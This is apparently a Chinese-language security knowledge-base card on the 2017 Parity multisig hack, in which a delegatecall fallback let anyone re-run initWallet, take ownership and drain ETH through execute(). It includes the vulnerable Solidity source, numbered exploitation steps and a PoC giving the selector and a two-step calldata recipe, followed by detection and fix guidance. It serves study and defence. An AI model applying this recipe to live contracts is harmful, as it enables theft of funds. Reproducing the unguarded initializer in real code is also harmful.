---
id: blockchain-solidity-parity-multisig-initwallet-reinit-delegatecall-execute-drain
title: Parity 多签钱包初始化函数可重复调用：fallback 的 _walletLibrary.delegatecall(msg.data) 把 initWallet 跑在钱包存储上重写 m_owners/m_required，随后 execute() 以 owner 身份转走全部 ETH
type: scenario
domain: blockchain
path: blockchain/solidity
technique: parity-multisig-initwallet-reinit-delegatecall-execute-drain
tags:
- blockchain
- solidity
- evm
- delegatecall
- multisig
- wallet
- initwallet
- access-control
- reinitialization
- parity
cve: []
affected_versions: Parity 钱包 1.5 版本及之后
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T08:01:41+08:00'
  notes: 已对照原文与 5 张截图核对：fallback delegatecall(msg.data)、initWallet/initMultiowned 无一次性校验、execute onlyowner 与 m_required==1 分支、only_uninitialized 修复、153,037 ETH 与被盗内部交易(26,793/44,055/82,189 Ether, 块 4041179/4043791/4043802)均一致；与既有『库合约自身未初始化+kill→suicide 冻结』卡为同根因的第二次事件，判 related。
url: /docs/blockchain/solidity/blockchain-solidity-parity-multisig-initwallet-reinit-delegatecall-execute-drain/
draft: false
kb_aliases:
- Parity 多签钱包漏洞
- Parity 多签钱包第一次事件
- initWallet 重复初始化
- initMultiowned 未校验
- delegatecall 重写 m_owners
- 多签钱包初始化可重入
- execute 转走全部 ETH
- _walletLibrary.delegatecall(msg.data)
---

## 一句话结论

Parity 多签钱包（2017-07-19 事件）的 `Wallet` 合约在 fallback 里对 `msg.value == 0 && msg.data.length > 0` 的调用执行 `_walletLibrary.delegatecall(msg.data)`，把任意 calldata 交给共享逻辑库 `wallet.sol` 在**钱包自己的存储**上执行；而库里的 `initWallet(_owners, _required, _daylimit)` → `initMultiowned()` 没有“是否已初始化”的校验，任何人都能反复调用。攻击者发一笔 `value = 0`、`msg.data = initWallet([攻击者], 1, 0)` 的交易，即可把钱包的 `m_owners[1]`/`m_ownerIndex` 改成自己、`m_required` 改成 1；再调用 `execute(攻击者, 钱包余额, "")`（`onlyowner` 的 `isOwner(msg.sender)` 已为真，`m_required == 1` 直接走 `_to.call.value(_value)(_data)`）把全部 ETH 转走，事件中共 153,037 ETH 被盗。

## 原理

- **delegatecall 的语义**：不改变 `msg`，但用调用者（钱包）的存储与余额上下文去执行被调合约（库）的代码。因此 `Wallet` 把 `msg.data` delegatecall 给库合约时，库函数里的读写都落在 **Wallet 自己的存储槽**上（`m_owners`、`m_ownerIndex`、`m_required` 等）。
- **钱包 fallback 无条件转发**（原事件源码）：
  ```solidity
  function() payable {
      // just being sent some cash?
      if (msg.value > 0)
          Deposit(msg.sender, msg.value);
      else if (msg.data.length > 0)
          _walletLibrary.delegatecall(msg.data);
  }
  ```
  对钱包地址发送 `value == 0` 且 `msg.data.length > 0` 的普通交易就会进入 `delegatecall` 分支，`msg.data` 完全由发送者指定 —— 等于把共享库里所有可被选择器命中的函数，以“钱包身份 + 钱包存储”暴露给任意人。
- **初始化函数可重复调用（根因）**：
  ```solidity
  function initWallet(address[] _owners, uint _required, uint _daylimit) {
      initDaylimit(_daylimit);
      initMultiowned(_owners, _required);
  }
  function initMultiowned(address[] _owners, uint _required) {
      m_numOwners = _owners.length + 1;
      m_owners[1] = uint(msg.sender);
      m_ownerIndex[uint(msg.sender)] = 1;
      for (uint i = 0; i < _owners.length; ++i) {
          m_owners[2 + i] = uint(_owners[i]);
          m_ownerIndex[uint(_owners[i])] = 2 + i;
      }
      m_required = _required;
  }
  ```
  `initWallet`/`initMultiowned` 没有任何 `only_uninitialized` 之类“只允许初始化一次”的守卫；`initMultiowned` 直接把 `msg.sender` 写成 `m_owners[1]` 并把 `m_required` 设为调用者给的 `_required`。即使钱包在部署时已经合法初始化过，攻击者仍可再次调用并整体覆盖 owner 列表与阈值。
- **攻击路径**：
  1. 向钱包地址发 `value = 0`、`msg.data.length > 0` 的交易，`msg.data` 为 `initWallet(address[],uint256,uint256)` 的 ABI 编码（`_owners=[攻击者]`、`_required=1`、`_daylimit=0`）：fallback 执行 `_walletLibrary.delegatecall(msg.data)` → 在钱包存储上跑 `initWallet → initMultiowned` → `m_owners[1] = 攻击者`、`m_ownerIndex[攻击者] = 1`、`m_numOwners = 2`、`m_required = 1`。
  2. 调用 `execute(address _to, uint _value, bytes _data)`（`external onlyowner`）：`onlyowner` 判断 `isOwner(msg.sender)`——owner 已被改写为攻击者，通过；函数体内 `if ((_data.length == 0 && underLimit(_value)) || m_required == 1)` 因 `m_required == 1` 成立，直接 `if (!_to.call.value(_value)(_data)) throw;`，把 `_value` 转给 `_to`（`_to = 攻击者, _value = 钱包全部余额, _data = ""`），全部 ETH 落入攻击者地址。
- **为什么成立**：`delegatecall` 把“库代码”和“钱包存储/余额”拼在一起；fallback 的 `delegatecall(msg.data)` 没有选择器白名单，而初始化函数既无一次性锁、又直接信任 `msg.sender` 与调用者参数来写 owner 和 `m_required`；`onlyowner` 只检查可被外部重写的 owner 存储，`execute` 又对 `m_required == 1` 开了“跳过多签确认直接转账”的分支——三处叠加即“无权限者改 owner → 绕过 onlyowner → 单签直接转走资金”。
- **影响与修复**：原文称 2017-07-19 Parity 发布安全警报，钱包软件 1.5 版本及之后存在该漏洞，确认被盗 153,037 ETH（后白帽找回约 377,000 受影响 ETH）。修复是在初始化函数加 `only_uninitialized` 修饰器：`modifier only_uninitialized { if (m_numOwners > 0) throw; _; }`，令已初始化（`m_numOwners > 0`）的钱包拒绝再次 init；该修复随后又在“库合约自身未初始化”上引出第二次事件（见 [[blockchain-solidity-uninitialized-library-external-initwallet-suicide-freeze]]）。

## 触发条件

- 钱包合约的 fallback 在 `msg.value == 0 && msg.data.length > 0` 时无条件执行 `_walletLibrary.delegatecall(msg.data)`（共享库模式，钱包只存 `_walletLibrary` 常量地址与状态）。
- 库合约里的初始化函数（`initWallet`/`initMultiowned`）为 external/public，且没有“只能初始化一次”的校验（无 `only_uninitialized`/initialized 标志），会按 `msg.sender`/`_owners` 重写 `m_owners`/`m_ownerIndex` 并由调用者设定 `m_required`。
- 钱包里存有 ETH；`execute()` 在 `m_required == 1`（或 `_data.length == 0 && underLimit(_value)`）时直接 `_to.call.value(_value)(_data)` 转账。
- 攻击者无需权限，只要求能向钱包地址发送交易；原文标注影响 Parity 钱包 1.5 版本及之后部署的多签钱包。
- 已加上 `only_uninitialized` 的新代码（`m_numOwners > 0` 即 throw）上该路径失效。

## 利用步骤

1. 定位使用 `wallet.sol` 多签库的钱包合约地址（读其 fallback 与常量 `_walletLibrary` 确认转发模式与库地址）。
2. 构造 `initWallet(address[] _owners, uint _required, uint _daylimit)` 的 calldata：`_owners = [攻击者地址]`、`_required = 1`、`_daylimit = 0`（选择器 `0xe46dcfeb`，ABI 编码见 PoC）。
3. 向钱包地址发送 `value = 0`、`data = 上述 calldata` 的交易 → 命中 fallback 的 `delegatecall` 分支 → 钱包存储被改写：`m_owners[1] = 攻击者`、`m_ownerIndex[攻击者] = 1`、`m_numOwners = 2`、`m_required = 1`。
4. 调用 `execute(攻击者, 钱包余额, "")`：`onlyowner` 的 `isOwner(msg.sender)` 为真，`m_required == 1` 直接 `_to.call.value(_value)(_data)` 把钱包全部 ETH 转给攻击者。
5. 验证：攻击者地址收到钱包全部余额（事件中攻击者合约 `MultiSigExploit-Hacker` 经多笔 Internal Transactions 归集 ETH）。

## PoC

```solidity
// 钱包侧 fallback：value=0 且 msg.data 非空 → 任意 calldata delegatecall 到共享库（在钱包存储上执行）
function() payable {
    if (msg.value > 0)
        Deposit(msg.sender, msg.value);
    else if (msg.data.length > 0)
        _walletLibrary.delegatecall(msg.data);
}

// 库侧 wallet.sol：初始化函数无 only_uninitialized 校验，可被反复调用
function initWallet(address[] _owners, uint _required, uint _daylimit) {
    initDaylimit(_daylimit);
    initMultiowned(_owners, _required);
}
function initMultiowned(address[] _owners, uint _required) {
    m_numOwners = _owners.length + 1;
    m_owners[1] = uint(msg.sender);
    m_ownerIndex[uint(msg.sender)] = 1;
    for (uint i = 0; i < _owners.length; ++i) {
        m_owners[2 + i] = uint(_owners[i]);
        m_ownerIndex[uint(_owners[i])] = 2 + i;
    }
    m_required = _required;
}

// 库侧：m_required == 1 时跳过确认，直接转账
function execute(address _to, uint _value, bytes _data) external onlyowner returns (bytes32 o_hash) {
    if ((_data.length == 0 && underLimit(_value)) || m_required == 1) {
        address created;
        if (_to == 0) {
            created = create(_value, _data);
        } else {
            if (!_to.call.value(_value)(_data))
                throw;
        }
        SingleTransact(msg.sender, _value, _to, _data, created);
    } else {
        // ... 多签确认流程
    }
}
```

```text
# 第 1 步：向钱包合约发 value = 0 的交易，msg.data = initWallet(address[],uint256,uint256) 的 ABI 编码
#   MethodID: 0xe46dcfeb
#   _owners = [<attacker>]（动态数组编码）、_required = 1、_daylimit = 0
#   → fallback: _walletLibrary.delegatecall(msg.data)
#   → 钱包存储被改写: m_owners[1]=attacker, m_ownerIndex[attacker]=1, m_numOwners=2, m_required=1

# 第 2 步：调用（经 fallback 转发到库的 execute）
#   execute(<attacker>, <wallet balance>, "")
#   → onlyowner: isOwner(msg.sender) 为真
#   → m_required == 1 分支: _to.call.value(_value)("") → 全部 ETH 转入 attacker
```

说明：仅用于授权测试/本地链复现；`<attacker>` 为攻击者地址，`<wallet balance>` 取钱包当前余额。原事件中攻击者合约 `MultiSigExploit-Hacker` 经多笔 Internal Transactions（26,793 / 44,055 / 82,189 Ether，块 4041179 / 4043791 / 4043802）共归集 153,037 ETH。

## 变体与关联

- 同代码库的第二次事件（加了 `only_uninitialized` 后，库合约自身 `m_numOwners == 0` 未初始化，任何人把库设为 owner 后 `kill→suicide` 使所有钱包冻结）：[[blockchain-solidity-uninitialized-library-external-initwallet-suicide-freeze]]。
- 通用 `fallback delegatecall(msg.data)` → 存储碰撞/owner 劫持：[[blockchain-solidity-fallback-delegatecall-storage-collision-owner-hijack]]、[[blockchain-solidity-delegatecall-library-slot0-owner-hijack]]、[[blockchain-solidity-proxy-storage-collision-multicall-admin-hijack]]。
- 其他“初始化可被抢先/重复”问题：[[blockchain-solidity-uninitialized-uups-proxy-initialize-frontrun]]（未初始化代理被抢 initialize）。
- 变体：任何经 fallback 暴露、会写 `m_owners`/`m_required`（或其它权限状态）的库函数，都可按同样方式被外部调用（如直接 `initMultiowned`）；若 `m_required` 非 1 但 `_data.length == 0 && underLimit(_value)` 成立，`execute` 也能在日限额内直接小额转出。
- 边界：目标已修复（`initWallet`/`initMultiowned` 带 `only_uninitialized`、`m_numOwners > 0` 即 throw）；fallback 不再对任意 `msg.data` delegatecall；钱包无余额或 owner 状态不在共享库存储布局中时失效。

## 检测与防御

- 检测：链上对多签钱包发 `value = 0` 且 `data` 选择器为 `initWallet(address[],uint256,uint256)`（`0xe46dcfeb`）/`initMultiowned` 的交易；非部署期出现 `m_numOwners`/`m_owners`/`m_required`/`m_ownerIndex` 的存储变更或对应事件；随后紧跟 `execute` 大额（接近全部余额）转出；监测攻击者合约 `MultiSigExploit-Hacker` 类归集地址。
- 防御：初始化函数加一次性锁（`only_uninitialized`：`if (m_numOwners > 0) throw;`）并在初始化后校验状态；fallback 不对任意 `msg.data` 做无选择器白名单的 delegatecall（改白名单转发）；多签 owner 变更、`m_required` 修改、大额转出做链上监控告警；使用已审计的库/代理模式并及时升级到修复版合约。
